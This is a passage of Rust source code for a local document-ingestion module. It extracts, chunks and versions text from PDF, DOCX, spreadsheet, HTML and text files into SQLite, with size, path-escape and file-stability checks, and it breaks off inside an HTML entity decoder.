//! Real local library document extraction, structure-aware chunking, security limits,
//! atomic versioned publication, and debounced directory watching.

use std::collections::HashSet;
use std::fs;
use std::io::{Cursor, Read};
use std::path::{Path, PathBuf};
use std::sync::{mpsc, Arc, Mutex};
use std::time::{Duration, SystemTime};

use calamine::{open_workbook_auto_from_rs, Data, Reader};
use docx_rs::{DocumentChild, ParagraphChild, RunChild, TableCellContent, TableChild, TableRowChild};
use notify_debouncer_mini::notify::RecursiveMode;
use notify_debouncer_mini::{new_debouncer, DebounceEventResult, DebouncedEventBatch};
use quick_xml::events::Event;
use quick_xml::Reader as XmlReader;
use rusqlite::{params, OptionalExtension};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use text_splitter::{ChunkConfig, MarkdownSplitter, TextSplitter};
use tokio::sync::{mpsc as tokio_mpsc, watch, Semaphore};
use tokio::task::JoinHandle;
use zip::ZipArchive;

use crate::adapter::CancellationToken;
use crate::config::LibrarySettings;
use crate::storage::{SoulStore, StorageError};

pub const EXTRACTOR_VERSION: &str = "clara-extract-v1";
pub const CHUNKER_VERSION: &str = "text-splitter-0.33-v1";

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
pub enum SupportedFormat {
    Txt,
    Markdown,
    Pdf,
    Docx,
    Xlsx,
    Ods,
    Html,
    Odt,
}

impl SupportedFormat {
    pub fn as_str(self) -> &'static str {
        match self {
            SupportedFormat::Txt => "txt",
            SupportedFormat::Markdown => "markdown",
            SupportedFormat::Pdf => "pdf",
            SupportedFormat::Docx => "docx",
            SupportedFormat::Xlsx => "xlsx",
            SupportedFormat::Ods => "ods",
            SupportedFormat::Html => "html",
            SupportedFormat::Odt => "odt",
        }
    }

    pub fn from_extension(path: &Path) -> Option<Self> {
        let ext = path.extension()?.to_str()?.to_ascii_lowercase();
        match ext.as_str() {
            "txt" | "log" | "csv" | "toml" | "json" | "rs" => Some(SupportedFormat::Txt),
            "md" | "markdown" => Some(SupportedFormat::Markdown),
            "pdf" => Some(SupportedFormat::Pdf),
            "docx" => Some(SupportedFormat::Docx),
            "xlsx" | "xlsm" => Some(SupportedFormat::Xlsx),
            "ods" => Some(SupportedFormat::Ods),
            "html" | "htm" => Some(SupportedFormat::Html),
            "odt" => Some(SupportedFormat::Odt),
            _ => None,
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct FormatCapability {
    pub format: String,
    pub supported: bool,
    pub extractor: String,
    pub notes: String,
}

/// Honest format capability matrix advertised by `clara-soul`.
pub fn format_capability_matrix() -> Vec<FormatCapability> {
    vec![
        FormatCapability {
            format: "txt".into(),
            supported: true,
            extractor: "strict-utf8".into(),
            notes: "Line & byte locators; rejects binary/zip/PDF bytes".into(),
        },
        FormatCapability {
            format: "markdown".into(),
            supported: true,
            extractor: "strict-utf8 + text-splitter(markdown)".into(),
            notes: "Preserves headings/code fences; line & byte locators".into(),
        },
        FormatCapability {
            format: "pdf (text-bearing)".into(),
            supported: true,
            extractor: "lopdf 0.47".into(),
            notes: "Page-level PdfPage locators; rejects encrypted PDFs".into(),
        },
        FormatCapability {
            format: "pdf (scanned / image-only OCR)".into(),
            supported: false,
            extractor: "none".into(),
            notes: "Marked needs_ocr; no unverified OCR binary bundled".into(),
        },
        FormatCapability {
            format: "docx".into(),
            supported: true,
            extractor: "docx-rs 0.4".into(),
            notes: "Headings, paragraphs, and table cell labels".into(),
        },
        FormatCapability {
            format: "xlsx / ods".into(),
            supported: true,
            extractor: "calamine 0.39".into(),
            notes: "Sheet/cell ranges keeping header columns with values".into(),
        },
        FormatCapability {
            format: "html".into(),
            supported: true,
            extractor: "quick-xml 0.41 (local-only)".into(),
            notes: "Strips script/style/noscript, decodes HTML entities, extracts headings/paragraphs/tables into HtmlSection locators; zero remote fetches".into(),
        },
        FormatCapability {
            format: "odt".into(),
            supported: true,
            extractor: "zip 8.6 + quick-xml 0.41".into(),
            notes: "Extracts content.xml headings, paragraphs, and tables into OdtParagraph locators with zip-bomb and decompression ratio guards".into(),
        },
    ]
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub enum DocumentLocator {
    TextRange {
        line_start: usize,
        line_end: usize,
        byte_start: usize,
        byte_end: usize,
    },
    PdfPage {
        page: u32,
        char_start: usize,
        char_end: usize,
    },
    DocxLocation {
        heading: Option<String>,
        paragraph_index: usize,
        table_cell: Option<String>,
    },
    SpreadsheetRange {
        sheet: String,
        cell_range: String,
    },
    HtmlSection {
        heading: Option<String>,
        section_index: usize,
        element: String,
    },
    OdtParagraph {
        heading: Option<String>,
        paragraph_index: usize,
        table_cell: Option<String>,
    },
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct ExtractedBlock {
    pub text: String,
    pub locator: DocumentLocator,
}

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
pub enum IngestionStatus {
    Ok,
    Unchanged,
    NeedsOcr,
    UnsupportedFormat,
    EncryptedOrCorrupt,
    Oversized,
    PermissionDenied,
    PathEscape,
    UnstableFile,
}

impl IngestionStatus {
    pub fn as_str(self) -> &'static str {
        match self {
            IngestionStatus::Ok => "ok",
            IngestionStatus::Unchanged => "unchanged",
            IngestionStatus::NeedsOcr => "needs_ocr",
            IngestionStatus::UnsupportedFormat => "unsupported_format",
            IngestionStatus::EncryptedOrCorrupt => "encrypted_or_corrupt",
            IngestionStatus::Oversized => "oversized",
            IngestionStatus::PermissionDenied => "permission_denied",
            IngestionStatus::PathEscape => "path_escape",
            IngestionStatus::UnstableFile => "unstable_file",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FileIngestionResult {
    pub doc_id: String,
    pub source_path: String,
    pub format: String,
    pub version: i64,
    pub chunks_written: usize,
    pub extracted_bytes: usize,
    pub status: IngestionStatus,
    pub warning: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DocumentStatusRow {
    pub doc_id: String,
    pub source_path: String,
    pub format: String,
    pub current_version: i64,
    pub content_hash: String,
    pub status: String,
    pub warnings: String,
    pub available_at_source: bool,
}

#[derive(Debug, Clone, Default)]
pub struct ScanReport {
    pub files_seen: usize,
    pub ingested: usize,
    pub unchanged: usize,
    pub failed: usize,
    pub missing_marked: usize,
    pub results: Vec<FileIngestionResult>,
}

#[derive(Debug)]
pub enum LibraryError {
    Storage(StorageError),
    Io(String),
}

impl std::fmt::Display for LibraryError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            LibraryError::Storage(e) => write!(f, "library storage error: {e}"),
            LibraryError::Io(msg) => write!(f, "library I/O error: {msg}"),
        }
    }
}

impl std::error::Error for LibraryError {}

impl From<StorageError> for LibraryError {
    fn from(value: StorageError) -> Self {
        LibraryError::Storage(value)
    }
}

impl From<rusqlite::Error> for LibraryError {
    fn from(value: rusqlite::Error) -> Self {
        LibraryError::Storage(StorageError::Sql(value))
    }
}

/// Scans `root`, extracts supported files safely, chunks via `text-splitter`,
/// and atomically publishes document versions in SQLite.
pub fn scan_and_ingest_directory(
    store: &mut SoulStore,
    root: &Path,
    settings: &LibrarySettings,
    chunk_max_chars: usize,
) -> Result<ScanReport, LibraryError> {
    if !root.exists() {
        return Ok(ScanReport::default());
    }
    let canon_root = fs::canonicalize(root)
        .map_err(|e| LibraryError::Io(format!("canonicalize {}: {e}", root.display())))?;

    let mut files = Vec::new();
    collect_files_bounded(&canon_root, &canon_root, 0, &mut files)?;

    let mut report = ScanReport::default();
    let mut seen_paths = HashSet::new();

    for path in files {
        let key = path.to_string_lossy().into_owned();
        seen_paths.insert(key.clone());
        report.files_seen += 1;
        let res = ingest_single_file(store, &canon_root, &path, settings, chunk_max_chars)?;
        match res.status {
            IngestionStatus::Ok => report.ingested += 1,
            IngestionStatus::Unchanged => report.unchanged += 1,
            _ => report.failed += 1,
        }
        report.results.push(res);
    }

    // Reconcile files missing from disk without deleting retained history.
    report.missing_marked = reconcile_missing_under_root(store, &canon_root, &seen_paths)?;

    Ok(report)
}

fn reconcile_missing_under_root(
    store: &mut SoulStore,
    canon_root: &Path,
    seen_paths: &HashSet<String>,
) -> Result<usize, LibraryError> {
    let mut stmt = store
        .conn()
        .prepare("SELECT doc_id, source_path FROM documents WHERE available_at_source = 1")?;
    let active_docs: Vec<(String, String)> = stmt
        .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))?
        .collect::<Result<Vec<_>, _>>()?;
    drop(stmt);

    let root_prefix = canon_root.to_string_lossy();
    let now = SoulStore::now_secs();
    let mut missing_marked = 0usize;
    for (doc_id, src_path) in active_docs {
        if !seen_paths.contains(&src_path) && src_path.starts_with(&*root_prefix) {
            mark_doc_missing_at_source(store, &doc_id, now)?;
            missing_marked += 1;
        }
    }
    Ok(missing_marked)
}

fn mark_doc_missing_at_source(store: &SoulStore, doc_id: &str, now: i64) -> Result<(), LibraryError> {
    store.conn().execute(
        "UPDATE documents SET available_at_source = 0, warnings = 'missing_at_source', updated_at = ?1 WHERE doc_id = ?2",
        params![now, doc_id],
    )?;
    store.conn().execute(
        "UPDATE memory_items SET unavailable_at_source = 1 WHERE source_id = ?1",
        params![doc_id],
    )?;
    Ok(())
}

fn collect_files_bounded(
    canon_root: &Path,
    dir: &Path,
    depth: usize,
    out: &mut Vec<PathBuf>,
) -> Result<(), LibraryError> {
    if depth > 16 {
        return Ok(());
    }
    let entries = match fs::read_dir(dir) {
        Ok(e) => e,
        Err(_) => return Ok(()),
    };
    for entry in entries.flatten() {
        let path = entry.path();
        let sym_meta = match fs::symlink_metadata(&path) {
            Ok(m) => m,
            Err(_) => continue,
        };
        if sym_meta.file_type().is_symlink() {
            // Check symlink target: record it as PathEscape candidate if it escapes root!
            out.push(path);
            continue;
        }
        if sym_meta.is_dir() {
            collect_files_bounded(canon_root, &path, depth + 1, out)?;
        } else if sym_meta.is_file() {
            out.push(path);
        }
    }
    Ok(())
}

struct PreparedFile {
    doc_id: String,
    canon_str: String,
    format: SupportedFormat,
    bytes: Vec<u8>,
    content_hash: String,
}

struct EarlyIngestionOutcome {
    result: FileIngestionResult,
    persist_status: bool,
}

fn make_failed_result(
    doc_id: String,
    source_path: String,
    format: String,
    status: IngestionStatus,
    warning: String,
    extracted_bytes: usize,
) -> FileIngestionResult {
    FileIngestionResult {
        doc_id,
        source_path,
        format,
        version: 0,
        chunks_written: 0,
        extracted_bytes,
        status,
        warning: Some(warning),
    }
}

fn io_error_status(err: &std::io::Error) -> IngestionStatus {
    if err.kind() == std::io::ErrorKind::PermissionDenied {
        IngestionStatus::PermissionDenied
    } else {
        IngestionStatus::EncryptedOrCorrupt
    }
}

fn prepare_file_bytes(
    canon_root: &Path,
    file_path: &Path,
    settings: &LibrarySettings,
) -> Result<PreparedFile, EarlyIngestionOutcome> {
    let raw_path_str = file_path.to_string_lossy().into_owned();
    let raw_doc_id = compute_doc_id(&raw_path_str);

    let canon_file = fs::canonicalize(file_path).map_err(|e| EarlyIngestionOutcome {
        result: make_failed_result(
            raw_doc_id.clone(),
            raw_path_str.clone(),
            "unknown".into(),
            io_error_status(&e),
            e.to_string(),
            0,
        ),
        persist_status: true,
    })?;

    if !canon_file.starts_with(canon_root) {
        let warn = format!(
            "blocked symlink/path escape outside library root: {}",
            canon_file.display()
        );
        return Err(EarlyIngestionOutcome {
            result: make_failed_result(
                raw_doc_id,
                raw_path_str,
                "blocked".into(),
                IngestionStatus::PathEscape,
                warn,
                0,
            ),
            persist_status: true,
        });
    }

    let canon_str = canon_file.to_string_lossy().into_owned();
    let doc_id = compute_doc_id(&canon_str);

    let Some(format) = SupportedFormat::from_extension(&canon_file) else {
        return Err(EarlyIngestionOutcome {
            result: make_failed_result(
                doc_id,
                canon_str,
                "unsupported".into(),
                IngestionStatus::UnsupportedFormat,
                "unsupported file extension".into(),
                0,
            ),
            persist_status: true,
        });
    };

    let meta_before = fs::metadata(&canon_file).map_err(|e| EarlyIngestionOutcome {
        result: make_failed_result(
            doc_id.clone(),
            canon_str.clone(),
            format.as_str().into(),
            io_error_status(&e),
            e.to_string(),
            0,
        ),
        persist_status: true,
    })?;

    let max_file_bytes = settings.max_file_mib * 1024 * 1024;
    if meta_before.len() > max_file_bytes {
        let warn = format!(
            "file size {} exceeds limit {} bytes",
            meta_before.len(),
            max_file_bytes
        );
        return Err(EarlyIngestionOutcome {
            result: make_failed_result(
                doc_id,
                canon_str,
                format.as_str().into(),
                IngestionStatus::Oversized,
                warn,
                0,
            ),
            persist_status: true,
        });
    }

    let bytes = fs::read(&canon_file).map_err(|e| EarlyIngestionOutcome {
        result: make_failed_result(
            doc_id.clone(),
            canon_str.clone(),
            format.as_str().into(),
            io_error_status(&e),
            e.to_string(),
            0,
        ),
        persist_status: true,
    })?;

    // Recheck stability after read to avoid ingesting half-written files.
    if let Ok(meta_after) = fs::metadata(&canon_file) {
        let m1 = meta_before.modified().unwrap_or(SystemTime::UNIX_EPOCH);
        let m2 = meta_after.modified().unwrap_or(SystemTime::UNIX_EPOCH);
        if meta_before.len() != meta_after.len()
            || bytes.len() as u64 != meta_after.len()
            || m1 != m2
        {
            return Err(EarlyIngestionOutcome {
                result: make_failed_result(
                    doc_id,
                    canon_str,
                    format.as_str().into(),
                    IngestionStatus::UnstableFile,
                    "file changed during read; deferring until stable".into(),
                    0,
                ),
                persist_status: false,
            });
        }
    }

    let content_hash = hex_sha256(&bytes);
    Ok(PreparedFile {
        doc_id,
        canon_str,
        format,
        bytes,
        content_hash,
    })
}

fn check_existing_unchanged(
    store: &SoulStore,
    prepared: &PreparedFile,
) -> Result<Option<FileIngestionResult>, LibraryError> {
    let existing: Option<(i64, String, String)> = store
        .conn()
        .query_row(
            "SELECT current_version, content_hash, status FROM documents WHERE doc_id = ?1",
            params![prepared.doc_id],
            |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
        )
        .optional()?;
    if let Some((ver, old_hash, old_status)) = existing {
        if old_hash == prepared.content_hash && old_status == "ok" {
            store.conn().execute(
                "UPDATE documents SET available_at_source = 1, updated_at = ?1 WHERE doc_id = ?2",
                params![SoulStore::now_secs(), prepared.doc_id],
            )?;
            return Ok(Some(FileIngestionResult {
                doc_id: prepared.doc_id.clone(),
                source_path: prepared.canon_str.clone(),
                format: prepared.format.as_str().into(),
                version: ver,
                chunks_written: 0,
                extracted_bytes: 0,
                status: IngestionStatus::Unchanged,
                warning: None,
            }));
        }
    }
    Ok(None)
}

fn extract_and_chunk_prepared(
    prepared: &PreparedFile,
    max_extracted_bytes: usize,
    chunk_max_chars: usize,
) -> Result<(usize, Vec<(String, DocumentLocator, usize, usize)>), (IngestionStatus, String, usize)>
{
    let extracted = extract_blocks(prepared.format, &prepared.bytes, max_extracted_bytes)
        .map_err(|(s, w)| (s, w, 0))?;
    let total_extracted: usize = extracted.iter().map(|b| b.text.len()).sum();
    if total_extracted > max_extracted_bytes {
        let warn = format!(
            "extracted size {total_extracted} exceeds limit {max_extracted_bytes} bytes"
        );
        return Err((IngestionStatus::Oversized, warn, total_extracted));
    }
    let chunks = chunk_extracted_blocks(prepared.format, &extracted, chunk_max_chars.max(64));
    Ok((total_extracted, chunks))
}

fn publish_document_chunks(
    store: &mut SoulStore,
    prepared: &PreparedFile,
    total_extracted: usize,
    chunks: &[(String, DocumentLocator, usize, usize)],
) -> Result<FileIngestionResult, LibraryError> {
    let now = SoulStore::now_secs();
    let next_ver = store.conn().query_row(
        "SELECT COALESCE(MAX(current_version), 0) + 1 FROM documents WHERE doc_id = ?1",
        params![prepared.doc_id],
        |r| r.get::<_, i64>(0),
    )?;

    // Atomic SQLite publication: previous version remains active until this transaction commits.
    let tx = store.conn_mut().transaction()?;
    tx.execute(
        "INSERT INTO documents(doc_id, source_path, format, current_version, content_hash, status, extractor_version, warnings, available_at_source, updated_at)
         VALUES (?1, ?2, ?3, ?4, ?5, 'ok', ?6, '', 1, ?7)
         ON CONFLICT(doc_id) DO UPDATE SET
           format = excluded.format,
           current_version = excluded.current_version,
           content_hash = excluded.content_hash,
           status = 'ok',
           extractor_version = excluded.extractor_version,
           warnings = '',
           available_at_source = 1,
           updated_at = excluded.updated_at",
        params![
            prepared.doc_id,
            prepared.canon_str,
            prepared.format.as_str(),
            next_ver,
            prepared.content_hash,
            EXTRACTOR_VERSION,
            now
        ],
    )?;

    // Clear FTS rows for older versions of this doc_id and insert new chunks.
    tx.execute(
        "DELETE FROM doc_chunks_fts WHERE chunk_id IN (SELECT chunk_id FROM document_chunks WHERE doc_id = ?1)",
        params![prepared.doc_id],
    )?;
    for (idx, (text, loc, cstart, cend)) in chunks.iter().enumerate() {
        let chunk_id = format!("{}:v{next_ver}:c{idx}", prepared.doc_id);
        let loc_json = serde_json::to_string(loc).unwrap_or_else(|_| "{}".into());
        let chash = hex_sha256(text.as_bytes());
        tx.execute(
            "INSERT INTO document_chunks(chunk_id, doc_id, doc_version, chunk_index, locator_json, char_start, char_end, text_content, content_hash)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9)",
            params![
                chunk_id,
                prepared.doc_id,
                next_ver,
                idx as i64,
                loc_json,
                *cstart as i64,
                *cend as i64,
                text,
                chash
            ],
        )?;
        tx.execute(
            "INSERT INTO doc_chunks_fts(chunk_id, text_content) VALUES (?1, ?2)",
            params![chunk_id, text],
        )?;
    }

    // Invalidate verification caches & mark beacons referencing this doc_id for refresh on update.
    tx.execute(
        "DELETE FROM verification_cache WHERE cache_key LIKE ?1",
        params![format!("%{}%", prepared.doc_id)],
    )?;
    tx.execute(
        "UPDATE recall_beacons SET priority = priority * 0.5 WHERE source_refs_json LIKE ?1",
        params![format!("%{}%", prepared.doc_id)],
    )?;
    tx.commit()?;

    Ok(FileIngestionResult {
        doc_id: prepared.doc_id.clone(),
        source_path: prepared.canon_str.clone(),
        format: prepared.format.as_str().into(),
        version: next_ver,
        chunks_written: chunks.len(),
        extracted_bytes: total_extracted,
        status: IngestionStatus::Ok,
        warning: None,
    })
}

/// Ingests one file under `canon_root` with full security, stability, and atomic publication checks.
pub fn ingest_single_file(
    store: &mut SoulStore,
    canon_root: &Path,
    file_path: &Path,
    settings: &LibrarySettings,
    chunk_max_chars: usize,
) -> Result<FileIngestionResult, LibraryError> {
    let prepared = match prepare_file_bytes(canon_root, file_path, settings) {
        Ok(p) => p,
        Err(early) => {
            if early.persist_status {
                let warn = early.result.warning.as_deref().unwrap_or("");
                record_file_status(
                    store,
                    &early.result.doc_id,
                    &early.result.source_path,
                    &early.result.format,
                    early.result.status,
                    warn,
                )?;
            }
            return Ok(early.result);
        }
    };

    if let Some(unchanged) = check_existing_unchanged(store, &prepared)? {
        return Ok(unchanged);
    }

    let max_extracted_bytes = (settings.max_extracted_mib * 1024 * 1024) as usize;
    let (total_extracted, chunks) =
        match extract_and_chunk_prepared(&prepared, max_extracted_bytes, chunk_max_chars) {
            Ok(ok) => ok,
            Err((status, warn, extracted_bytes)) => {
                record_file_status(
                    store,
                    &prepared.doc_id,
                    &prepared.canon_str,
                    prepared.format.as_str(),
                    status,
                    &warn,
                )?;
                return Ok(make_failed_result(
                    prepared.doc_id,
                    prepared.canon_str,
                    prepared.format.as_str().into(),
                    status,
                    warn,
                    extracted_bytes,
                ));
            }
        };

    publish_document_chunks(store, &prepared, total_extracted, &chunks)
}

/// Shared-store variant used by concurrent daemon workers so CPU-heavy extraction runs unlocked.
fn ingest_single_file_shared(
    store: &Arc<Mutex<SoulStore>>,
    canon_root: &Path,
    file_path: &Path,
    settings: &LibrarySettings,
    chunk_max_chars: usize,
) -> Result<FileIngestionResult, LibraryError> {
    let prepared = match prepare_file_bytes(canon_root, file_path, settings) {
        Ok(p) => p,
        Err(early) => {
            if early.persist_status {
                let guard = store
                    .lock()
                    .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
                let warn = early.result.warning.as_deref().unwrap_or("");
                record_file_status(
                    &guard,
                    &early.result.doc_id,
                    &early.result.source_path,
                    &early.result.format,
                    early.result.status,
                    warn,
                )?;
            }
            return Ok(early.result);
        }
    };

    {
        let guard = store
            .lock()
            .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
        if let Some(unchanged) = check_existing_unchanged(&guard, &prepared)? {
            return Ok(unchanged);
        }
    }

    let max_extracted_bytes = (settings.max_extracted_mib * 1024 * 1024) as usize;
    let (total_extracted, chunks) =
        match extract_and_chunk_prepared(&prepared, max_extracted_bytes, chunk_max_chars) {
            Ok(ok) => ok,
            Err((status, warn, extracted_bytes)) => {
                let guard = store
                    .lock()
                    .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
                record_file_status(
                    &guard,
                    &prepared.doc_id,
                    &prepared.canon_str,
                    prepared.format.as_str(),
                    status,
                    &warn,
                )?;
                return Ok(make_failed_result(
                    prepared.doc_id,
                    prepared.canon_str,
                    prepared.format.as_str().into(),
                    status,
                    warn,
                    extracted_bytes,
                ));
            }
        };

    let mut guard = store
        .lock()
        .map_err(|_| LibraryError::Io("SoulStore mutex poisoned".into()))?;
    publish_document_chunks(&mut guard, &prepared, total_extracted, &chunks)
}

fn record_file_status(
    store: &SoulStore,
    doc_id: &str,
    source_path: &str,
    format: &str,
    status: IngestionStatus,
    warning: &str,
) -> Result<(), LibraryError> {
    let now = SoulStore::now_secs();
    store.conn().execute(
        "INSERT INTO documents(doc_id, source_path, format, current_version, content_hash, status, extractor_version, warnings, available_at_source, updated_at)
         VALUES (?1, ?2, ?3, 0, '', ?4, ?5, ?6, 1, ?7)
         ON CONFLICT(doc_id) DO UPDATE SET
           status = excluded.status,
           warnings = excluded.warnings,
           updated_at = excluded.updated_at",
        params![
            doc_id,
            source_path,
            format,
            status.as_str(),
            EXTRACTOR_VERSION,
            warning,
            now
        ],
    )?;
    Ok(())
}

/// Lists per-file status rows for desktop UI & diagnostics.
pub fn list_document_statuses(store: &SoulStore) -> Result<Vec<DocumentStatusRow>, LibraryError> {
    let mut stmt = store.conn().prepare(
        "SELECT doc_id, source_path, format, current_version, content_hash, status, warnings, available_at_source
         FROM documents ORDER BY updated_at DESC",
    )?;
    let rows = stmt
        .query_map([], |r| {
            Ok(DocumentStatusRow {
                doc_id: r.get(0)?,
                source_path: r.get(1)?,
                format: r.get(2)?,
                current_version: r.get(3)?,
                content_hash: r.get(4)?,
                status: r.get(5)?,
                warnings: r.get(6)?,
                available_at_source: r.get::<_, i64>(7)? == 1,
            })
        })?
        .collect::<Result<Vec<_>, _>>()?;
    Ok(rows)
}

fn extract_blocks(
    format: SupportedFormat,
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    match format {
        SupportedFormat::Txt | SupportedFormat::Markdown => {
            if bytes.starts_with(b"%PDF-") || bytes.starts_with(b"PK\x03\x04") || bytes.contains(&0) {
                return Err((
                    IngestionStatus::EncryptedOrCorrupt,
                    "binary/archive bytes supplied with text extension".into(),
                ));
            }
            let text = std::str::from_utf8(bytes).map_err(|e| {
                (
                    IngestionStatus::EncryptedOrCorrupt,
                    format!("invalid UTF-8 text: {e}"),
                )
            })?;
            if text.trim().is_empty() {
                return Err((IngestionStatus::NeedsOcr, "empty text document".into()));
            }
            let line_end = text.lines().count().max(1);
            Ok(vec![ExtractedBlock {
                text: text.to_string(),
                locator: DocumentLocator::TextRange {
                    line_start: 1,
                    line_end,
                    byte_start: 0,
                    byte_end: bytes.len(),
                },
            }])
        }
        SupportedFormat::Pdf => extract_pdf(bytes, max_extracted_bytes),
        SupportedFormat::Docx => extract_docx(bytes, max_extracted_bytes),
        SupportedFormat::Xlsx | SupportedFormat::Ods => extract_spreadsheet(bytes, max_extracted_bytes),
        SupportedFormat::Html => extract_html(bytes, max_extracted_bytes),
        SupportedFormat::Odt => extract_odt(bytes, max_extracted_bytes),
    }
}

fn extract_pdf(
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    let doc = lopdf::Document::load_mem(bytes).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("PDF parse failed: {e}"),
        )
    })?;
    if doc.is_encrypted() {
        return Err((
            IngestionStatus::EncryptedOrCorrupt,
            "PDF is encrypted; cannot extract without credentials".into(),
        ));
    }
    let pages = doc.get_pages();
    if pages.len() > 2000 {
        return Err((
            IngestionStatus::Oversized,
            format!("PDF page count {} exceeds limit 2000", pages.len()),
        ));
    }
    let mut blocks = Vec::new();
    let mut total_chars = 0usize;
    let mut running_bytes = 0usize;

    for (&page_num, _) in &pages {
        let text = doc
            .extract_text_with_limit(&[page_num], max_extracted_bytes)
            .map_err(|e| {
                (
                    IngestionStatus::EncryptedOrCorrupt,
                    format!("PDF page {page_num} decode error: {e}"),
                )
            })?;
        let cleaned = text.trim().to_string();
        if !cleaned.is_empty() {
            running_bytes += cleaned.len();
            if running_bytes > max_extracted_bytes {
                return Err((
                    IngestionStatus::Oversized,
                    "PDF decompressed text exceeds extraction limit".into(),
                ));
            }
            let char_count = cleaned.chars().count();
            total_chars += char_count;
            blocks.push(ExtractedBlock {
                text: cleaned,
                locator: DocumentLocator::PdfPage {
                    page: page_num,
                    char_start: 0,
                    char_end: char_count,
                },
            });
        }
    }

    if total_chars < 4 {
        return Err((
            IngestionStatus::NeedsOcr,
            "PDF contains no extractable text layer (scanned/image PDF)".into(),
        ));
    }
    Ok(blocks)
}

fn extract_docx(
    bytes: &[u8],
    max_extracted_bytes: usize,
) -> Result<Vec<ExtractedBlock>, (IngestionStatus, String)> {
    let docx = docx_rs::read_docx(bytes).map_err(|e| {
        (
            IngestionStatus::EncryptedOrCorrupt,
            format!("DOCX parse failed: {e}"),
        )
    })?;
    let mut blocks = Vec::new();
    let mut current_heading: Option<String> = None;
    let mut para_idx = 0usize;
    let mut total_bytes = 0usize;

    for child in &docx.document.children {
        match child {
            DocumentChild::Paragraph(p) => {
                let text = collect_paragraph_text(p);
                let trimmed = text.trim();
                if trimmed.is_empty() {
                    para_idx += 1;
                    continue;
                }
                let is_heading = p
                    .property
                    .style
                    .as_ref()
                    .map(|s| s.val.to_ascii_lowercase().contains("heading"))
                    .unwrap_or(false);
                if is_heading {
                    current_heading = Some(trimmed.to_string());
                }
                total_bytes += trimmed.len();
                if total_bytes > max_extracted_bytes {
                    return Err((
                        IngestionStatus::Oversized,
                        "DOCX extracted text exceeds limit".into(),
                    ));
                }
                blocks.push(ExtractedBlock {
                    text: trimmed.to_string(),
                    locator: DocumentLocator::DocxLocation {
                        heading: current_heading.clone(),
                        paragraph_index: para_idx,
                        table_cell: None,
                    },
                });
                para_idx += 1;
            }
            DocumentChild::Table(tbl) => {
                let mut headers: Vec<String> = Vec::new();
                for (row_idx, row_child) in tbl.rows.iter().enumerate() {
                    let TableChild::TableRow(row) = row_child;
                    let mut row_cells = Vec::new();
                    for cell_child in &row.cells {
                        let TableRowChild::TableCell(cell) = cell_child;
                        let mut cell_txt = Vec::new();
                        for content in &cell.children {
                            if let TableCellContent::Paragraph(p) = content {
                                let t = collect_paragraph_text(p);
                                if !t.trim().is_empty() {
                                    cell_txt.push(t.trim().to_string());
                                }
                            }
                        }
                        row_cells.push(cell_txt.join(" "));
                    }
                    if row_idx == 0 {
                        headers = row_cells.clone();
                    }
                    let formatted = format_table_row_with_headers(row_idx, &headers, &row_cells);
                    if !formatted.trim().is_empty() {
                        total_bytes += formatted.len();
                        if total_bytes > max_extracted_bytes {
                            return Err((
                                IngestionStatus::Oversized,
                                "DOCX table text exceeds limit".into(),
                            ));
                        }
                        blocks.push(ExtractedBlock {
                            text: formatted,
                            locator: DocumentLocator::DocxLocation {
                                heading: current_heading.clone(),
                                paragraph_index: para_idx,
                                table_cell: Some(format!("row_{row_idx}")),
                            },
                        });
                    }
                }
            }
            _ => {}
        }
    }

    if blocks.is_empty() {
        return Err((
            IngestionStatus::NeedsOcr,
            "DOCX contained no extractable text".into(),
        ));
    }
    Ok(blocks)
}

fn format_table_row_with_headers(
    row_idx: usize,
    headers: &[String],
    row_cells: &[String],
) -> String {
    if row_idx > 0 && !headers.is_empty() {
        row_cells
            .iter()
            .enumerate()
            .filter(|(_, v)| !v.is_empty())
            .map(|(c, v)| {
                let h = headers.get(c).map(|s| s.as_str()).unwrap_or("");
                if h.is_empty() {
                    v.clone()
                } else {
                    format!("{h}: {v}")
                }
            })
            .collect::<Vec<_>>()
            .join(" | ")
    } else {
        row_cells
            .iter()
            .filter(|v| !v.is_empty())
            .cloned()
            .collect::<Vec<_>>()
            .join(" | ")
    }
}

fn normalize_ws(input: &str) -> String {
    input.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn decode_xml_or_html_ref(raw_ref: &str, html_entities: bool) -> String {
    if let Some(num_spec) = raw_ref.strip_prefix('#') {
        let parsed = if let Some(hex) = num_spec.strip_prefix('x').or_else(|| num_spec.strip_prefix('X')) {
            u32::from_str_radix(hex, 16).ok()
        } else {
            num_spec.parse::<u32>().ok()
        };
        if let Some(code) = parsed {
            let mapped = if html_entities {
                match code {
                    0x80 => Some('\u{20AC}'),
                    0x82 => Some('\u{201A}'),
                    0x83 => Some('\u{0192}'),
                    0x84 => Some('\u{201E}'),
                    0x85 => Some('\u{2026}'),
                    0x86 => Some('\u{2020}'),
                    0x87 => Some('\u{2021}'),
                    0x88 => Some('\u{02C6}'),
                    0x89 => Some('\u{2030}'),
                    0x8A => Some('\u{0160}'),
                    0x8B => Some('\u{2039}'),
                    0x8C => Some('\u{0152}'),
                    0x8E => Some('\u{017D}'),
                    0x91 => Some('\u{2018}'),
                    0x92 => Some('\u{2019}'),
                    0x93 => Some('\u{201C}'),
                    0x94 => Some('\u{201D}'),
